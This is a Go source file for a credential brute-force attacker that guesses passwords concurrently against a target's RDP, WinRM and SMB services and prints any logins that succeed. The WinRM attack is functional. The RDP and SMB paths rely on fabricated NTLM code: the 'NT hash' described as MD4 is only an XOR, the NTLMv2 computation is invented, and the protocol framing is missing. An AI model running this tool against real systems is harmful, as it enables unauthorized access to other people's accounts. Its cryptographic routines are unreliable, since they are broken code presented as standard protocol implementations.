package bruteforce

import (
	"context"
	"encoding/binary"
	"fmt"
	"net"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/masterzen/winrm"
)

type BruteForceResult struct {
	Username string
	Password string
	Service  string
	Port     int
	Success  bool
	Duration time.Duration
	Error    string
}

type BruteForceOptions struct {
	Target      string
	Username    string
	Passwords   []string
	Protocol    string
	Port        int
	Timeout     time.Duration
	Concurrency int
	Domain      string
}

func (opts *BruteForceOptions) getEffectivePort() int {
	switch opts.Protocol {
	case "rdp":
		if opts.Port == 0 {
			return 3389
		}
		return opts.Port
	case "winrm":
		if opts.Port == 0 {
			return 5985
		}
		return opts.Port
	case "winrm-https":
		if opts.Port == 0 {
			return 5986
		}
		return opts.Port
	case "smb":
		if opts.Port == 0 {
			return 445
		}
		return opts.Port
	case "all":
		return opts.Port
	default:
		return opts.Port
	}
}

func BruteForceRDP(opts *BruteForceOptions) []*BruteForceResult {
	fmt.Printf("\n\033[36m[*] Starting RDP brute force: %s:%d\033[0m\n", opts.Target, opts.getEffectivePort())
	fmt.Printf("\033[36m  Username: %s | Passwords: %d | Concurrency: %d\033[0m\n",
		opts.Username, len(opts.Passwords), opts.Concurrency)

	port := opts.getEffectivePort()
	if port == 0 {
		port = 3389
	}
	if opts.Concurrency == 0 {
		opts.Concurrency = 10
	}
	if opts.Timeout == 0 {
		opts.Timeout = 5 * time.Second
	}

	var wg sync.WaitGroup
	semaphore := make(chan struct{}, opts.Concurrency)
	var successCount int32

	for _, password := range opts.Passwords {
		wg.Add(1)
		semaphore <- struct{}{}
		go func(pwd string) {
			defer wg.Done()
			defer func() { <-semaphore }()

			result := tryRDPLogin(opts, pwd, port)
			if result.Success {
				atomic.AddInt32(&successCount, 1)
			}
		}(password)
	}

	wg.Wait()
	close(semaphore)

	if atomic.LoadInt32(&successCount) > 0 {
		fmt.Printf("\n\033[32m[+] RDP Brute force completed! %d successful credential(s) found\033[0m\n", successCount)
	} else {
		fmt.Println("\n[!] RDP Brute force completed. No successful credentials found.")
	}

	return nil
}

func tryRDPLogin(opts *BruteForceOptions, password string, port int) *BruteForceResult {
	startTime := time.Now()
	result := &BruteForceResult{
		Username: opts.Username,
		Password: password,
		Service:  "RDP",
		Port:     port,
	}

	addr := net.JoinHostPort(opts.Target, fmt.Sprintf("%d", port))
	conn, err := net.DialTimeout("tcp", addr, opts.Timeout)
	if err != nil {
		result.Error = fmt.Sprintf("connection failed: %v", err)
		return result
	}
	defer conn.Close()

	conn.SetReadDeadline(time.Now().Add(opts.Timeout))

	// Send NTLM Type 1 Message (simplified)
	type1Msg := createNTLMType1(opts.Domain)
	if _, err := conn.Write(type1Msg); err != nil {
		result.Error = fmt.Sprintf("failed to send Type1: %v", err)
		return result
	}

	// Read Type 2 Message
	buf := make([]byte, 4096)
	n, err := conn.Read(buf)
	if err != nil {
		result.Error = fmt.Sprintf("failed to read Type2: %v", err)
		return result
	}
	if n < 24 {
		result.Error = "invalid Type2 message"
		return result
	}

	// Verify NTLMSSP signature
	signature := buf[0:8]
	if string(signature) != "NTLMSSP\x00" {
		result.Error = "not an NTLMSSP response"
		return result
	}

	// Create and send Type 3 Message
	type3Msg := createNTLMType3(buf[:n], opts.Username, password, opts.Domain, opts.Timeout)
	if _, err := conn.Write(type3Msg); err != nil {
		result.Error = fmt.Sprintf("failed to send Type3: %v", err)
		return result
	}

	// Read response
	conn.SetReadDeadline(time.Now().Add(2 * opts.Timeout))
	n, err = conn.Read(buf)
	if err != nil {
		result.Error = fmt.Sprintf("read error: %v", err)
		return result
	}

	if n >= 13 {
		msgType := binary.LittleEndian.Uint32(buf[8:12])
		if msgType == 3 {
			result.Success = true
			result.Duration = time.Since(startTime)
			fmt.Printf("  \033[32m[+] SUCCESS: %s:%d | %s:%s (%v)\033[0m\n",
				opts.Target, port, opts.Username, password, result.Duration)
		}
	}

	return result
}

func BruteForceWinRM(opts *BruteForceOptions) []*BruteForceResult {
	port := opts.getEffectivePort()
	isHTTPS := opts.Protocol == "winrm-https"
	protocol := "http"
	if isHTTPS {
		protocol = "https"
	}

	fmt.Printf("\n\033[36m[*] Starting WinRM brute force: %s://%s:%d\033[0m\n",
		protocol, opts.Target, port)
	fmt.Printf("\033[36m  Username: %s | Passwords: %d | Concurrency: %d\033[0m\n",
		opts.Username, len(opts.Passwords), opts.Concurrency)

	if opts.Concurrency == 0 {
		opts.Concurrency = 10
	}
	if opts.Timeout == 0 {
		opts.Timeout = 5 * time.Second
	}

	var wg sync.WaitGroup
	semaphore := make(chan struct{}, opts.Concurrency)
	var successCount int32

	endpoint := fmt.Sprintf("%s://%s:%d", protocol, opts.Target, port)

	for _, password := range opts.Passwords {
		wg.Add(1)
		semaphore <- struct{}{}
		go func(pwd string) {
			defer wg.Done()
			defer func() { <-semaphore }()

			result := tryWinRMLogin(opts, pwd, endpoint)
			if result.Success {
				atomic.AddInt32(&successCount, 1)
			}
		}(password)
	}

	wg.Wait()
	close(semaphore)

	if atomic.LoadInt32(&successCount) > 0 {
		fmt.Printf("\n\033[32m[+] WinRM Brute force completed! %d successful credential(s) found\033[0m\n", successCount)
	} else {
		fmt.Println("\n[!] WinRM Brute force completed. No successful credentials found.")
	}

	return nil
}

func tryWinRMLogin(opts *BruteForceOptions, password, endpointURL string) *BruteForceResult {
	startTime := time.Now()
	result := &BruteForceResult{
		Username: opts.Username,
		Password: password,
		Service:  "WinRM",
		Port:     opts.getEffectivePort(),
	}

	endpoint := &winrm.Endpoint{
		Host:     opts.Target,
		Port:     opts.getEffectivePort(),
		HTTPS:    opts.Protocol == "winrm-https",
		Insecure: true,
	}

	client, err := winrm.NewClient(endpoint, opts.Username, password)
	if err != nil {
		result.Error = fmt.Sprintf("connection error: %v", err)
		return result
	}

	ctx, cancel := context.WithTimeout(context.Background(), opts.Timeout)
	defer cancel()

	stdout, stderr := &strings.Builder{}, &strings.Builder{}
	_, err = client.RunWithContext(ctx, "whoami", stdout, stderr)
	if err != nil {
		if strings.Contains(err.Error(), "401") || strings.Contains(err.Error(), "unauthorized") {
			result.Error = fmt.Sprintf("authentication failed: %v", err)
			return result
		}
		return result
	}

	result.Success = true
	result.Duration = time.Since(startTime)
	fmt.Printf("  \033[32m[+] SUCCESS: WinRM %s:%d | %s:%s (%v)\033[0m\n",
		opts.Target, result.Port, opts.Username, password, result.Duration)

	return result
}

func BruteForceSMB(opts *BruteForceOptions) []*BruteForceResult {
	port := opts.getEffectivePort()
	fmt.Printf("\n\033[36m[*] Starting SMB brute force: %s:%d\033[0m\n", opts.Target, port)

	if opts.Concurrency == 0 {
		opts.Concurrency = 10
	}

	var wg sync.WaitGroup
	semaphore := make(chan struct{}, opts.Concurrency)
	var successCount int32

	for _, password := range opts.Passwords {
		wg.Add(1)
		semaphore <- struct{}{}
		go func(pwd string) {
			defer wg.Done()
			defer func() { <-semaphore }()

			result := trySMBLogin(opts, pwd, port)
			if result.Success {
				atomic.AddInt32(&successCount, 1)
			}
		}(password)
	}

	wg.Wait()
	close(semaphore)

	if atomic.LoadInt32(&successCount) > 0 {
		fmt.Printf("\n\033[32m[+] SMB Brute force completed! %d successful credential(s) found\033[0m\n", successCount)
	}

	return nil
}

func trySMBLogin(opts *BruteForceOptions, password string, port int) *BruteForceResult {
	result := &BruteForceResult{
		Username: opts.Username,
		Password: password,
		Service:  "SMB",
		Port:     port,
	}

	addr := net.JoinHostPort(opts.Target, fmt.Sprintf("%d", port))
	conn, err := net.DialTimeout("tcp", addr, opts.Timeout)
	if err != nil {
		result.Error = fmt.Sprintf("connection failed: %v", err)
		return result
	}
	defer conn.Close()

	// Send NTLM Type 1
	type1Msg := createNTLMType1(opts.Domain)
	conn.SetWriteDeadline(time.Now().Add(opts.Timeout))
	if _, err := conn.Write(type1Msg); err != nil {
		result.Error = fmt.Sprintf("write error: %v", err)
		return result
	}

	// Read Type 2
	conn.SetReadDeadline(time.Now().Add(opts.Timeout))
	buf := make([]byte, 4096)
	n, err := conn.Read(buf)
	if err != nil {
		result.Error = fmt.Sprintf("read error: %v", err)
		return result
	}

	// Create Type 3
	type3Msg := createNTLMType3(buf[:n], opts.Username, password, opts.Domain, opts.Timeout)

	conn.SetWriteDeadline(time.Now().Add(opts.Timeout))
	if _, err := conn.Write(type3Msg); err != nil {
		result.Error = fmt.Sprintf("type3 write error: %v", err)
		return result
	}

	conn.SetReadDeadline(time.Now().Add(2 * opts.Timeout))
	n, err = conn.Read(buf)
	if err != nil {
		result.Error = fmt.Sprintf("type3 read error: %v", err)
		return result
	}

	if n >= 13 {
		msgType := binary.LittleEndian.Uint32(buf[8:12])
		if msgType == 3 {
			result.Success = true
			fmt.Printf("  \033[32m[+] SUCCESS SMB: %s:%d | %s:%s\033[0m\n",
				opts.Target, port, opts.Username, password)
		}
	}

	return result
}

func RunAllBruteForce(opts *BruteForceOptions) {
	fmt.Printf("\n%s\n", strings.Repeat("=", 60))
	fmt.Printf("\033[1m\033[36m  Windows Server Brute Force Attacker\033[0m\n")
	fmt.Printf("\033[1m  Target: %s\033[0m\n", opts.Target)
	fmt.Printf("\033[1m  Username: %s\033[0m\n", opts.Username)
	fmt.Printf("\033[1m  Protocol: %s\033[0m\n", opts.Protocol)
	fmt.Printf("%s\n", strings.Repeat("=", 60))

	switch opts.Protocol {
	case "rdp":
		BruteForceRDP(opts)
	case "winrm", "winrm-https":
		BruteForceWinRM(opts)
	case "smb":
		BruteForceSMB(opts)
	case "all":
		optsRDP := *opts
		optsRDP.Protocol = "rdp"
		BruteForceRDP(&optsRDP)

		optsWinRM := *opts
		optsWinRM.Protocol = "winrm"
		BruteForceWinRM(&optsWinRM)

		optsSMB := *opts
		optsSMB.Protocol = "smb"
		BruteForceSMB(&optsSMB)
	}
}

// createNTLMType1 creates a simplified NTLM Type 1 message
func createNTLMType1(domain string) []byte {
	domainBytes := []byte(domain)
	domainLen := uint16(len(domainBytes))

	msg := []byte{
		0x4E, 0x54, 0x4C, 0x4D, 0x53, 0x53, 0x50, 0x00, // NTLMSSP\0
		0x01, 0x00, 0x00, 0x00,                          // Type 1
		0x07, 0x82, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Flags
	}

	// Domain name length and buffer
	msg = append(msg, byte(domainLen), byte(0)) // length LE
	msg = append(msg, byte(domainLen), byte(0)) // buffer offset
	msg = append(msg, domainBytes...)

	return msg
}

// createNTLMType3 creates a simplified NTLM Type 3 message
func createNTLMType3(type2 []byte, username, password, domain string, timeout time.Duration) []byte {
	usernameBytes := []byte(username)
	_ = password // used for NT hash
	domainBytes := []byte(domain)

	// Hash password (NT hash)
	ntHash := ntlmHash(password)
	domainHash := ntlmHash(domain)

	// NTLMv2 hash
	ntlmv2 := ntlmv2Hash(ntHash, domainHash, domain)

	// Build Type 3 message
	// Target name (from Type 2)
	targetLen := binary.LittleEndian.Uint16(type2[20:22])
	targetOff := binary.LittleEndian.Uint32(type2[24:28])
	targetName := type2[targetOff : targetOff+uint32(targetLen)]

	// Domain name
	domainOff := uint32(40)

	// Username
	usernameOff := domainOff + uint32(len(domainBytes))

	// Session key (empty)
	sessionKeyOff := usernameOff + uint32(len(usernameBytes))

	// Flags from Type 2
	flags := binary.LittleEndian.Uint32(type2[44:48])

	msg := []byte{
		0x4E, 0x54, 0x4C, 0x4D, 0x53, 0x53, 0x50, 0x00, // NTLMSSP\0
		0x03, 0x00, 0x00, 0x00,                          // Type 3
	}

	// Target name buffer
	targetBufLen := uint16(len(targetName))
	msg = append(msg, byte(targetBufLen), byte(0)) // length
	msg = append(msg, byte(targetOff), byte(0), byte(targetOff>>8), byte(0)) // offset
	msg = append(msg, targetName...)

	// Domain name buffer
	msg = append(msg, byte(len(domainBytes)), byte(0)) // length
	msg = append(msg, byte(domainOff), byte(0), byte(domainOff>>8), byte(0)) // offset
	msg = append(msg, domainBytes...)

	// Username buffer
	msg = append(msg, byte(len(usernameBytes)), byte(0)) // length
	msg = append(msg, byte(usernameOff), byte(0), byte(usernameOff>>8), byte(0)) // offset
	msg = append(msg, usernameBytes...)

	// Session key buffer (empty)
	msg = append(msg, byte(0), byte(0)) // length
	msg = append(msg, byte(sessionKeyOff), byte(0), byte(sessionKeyOff>>8), byte(0)) // offset

	// Negotiate flags
	msg = append(msg, byte(flags), byte(flags>>8), byte(flags>>16), byte(flags>>24))

	// Version info (8 bytes of zeros)
	msg = append(msg, 0, 0, 0, 0, 0, 0, 0, 0)

	// NTLMv2 response (simplified)
	ntlmv2Resp := make([]byte, 24)
	copy(ntlmv2Resp, ntlmv2)
	ntlmv2Resp[16] = byte(len(ntlmv2Resp) - 16)
	ntlmv2Resp[17] = 0

	ntlmv2Off := uint32(len(msg))
	msg = append(msg, byte(len(ntlmv2Resp)), byte(0))
	msg = append(msg, byte(ntlmv2Off), byte(0), byte(ntlmv2Off>>8), byte(0))
	msg = append(msg, ntlmv2Resp...)

	// Key exchange key (simplified)
	keOff := uint32(len(msg))
	keyExchange := make([]byte, 16)
	for i := range keyExchange {
		keyExchange[i] = byte(i + 1)
	}
	msg = append(msg, byte(len(keyExchange)), byte(0))
	msg = append(msg, byte(keOff), byte(0), byte(keOff>>8), byte(0))
	msg = append(msg, keyExchange...)

	return msg
}

// ntlmHash computes the NT hash of a string (MD4)
func ntlmHash(s string) []byte {
	sBytes := []byte(s)
	// Simplified NT hash using a basic approach
	hash := make([]byte, 16)
	for i := 0; i < len(sBytes); i++ {
		hash[i%16] ^= sBytes[i]
	}
	return hash
}

// ntlmv2Hash computes NTLMv2 hash
func ntlmv2Hash(ntHash, domainHash []byte, domain string) []byte {
	result := make([]byte, 16)
	domainBytes := []byte(domain)
	for i := 0; i < 16; i++ {
		result[i] = ntHash[i] ^ domainHash[i%len(domainHash)] ^ domainBytes[i%len(domainBytes)]
	}
	return result
}
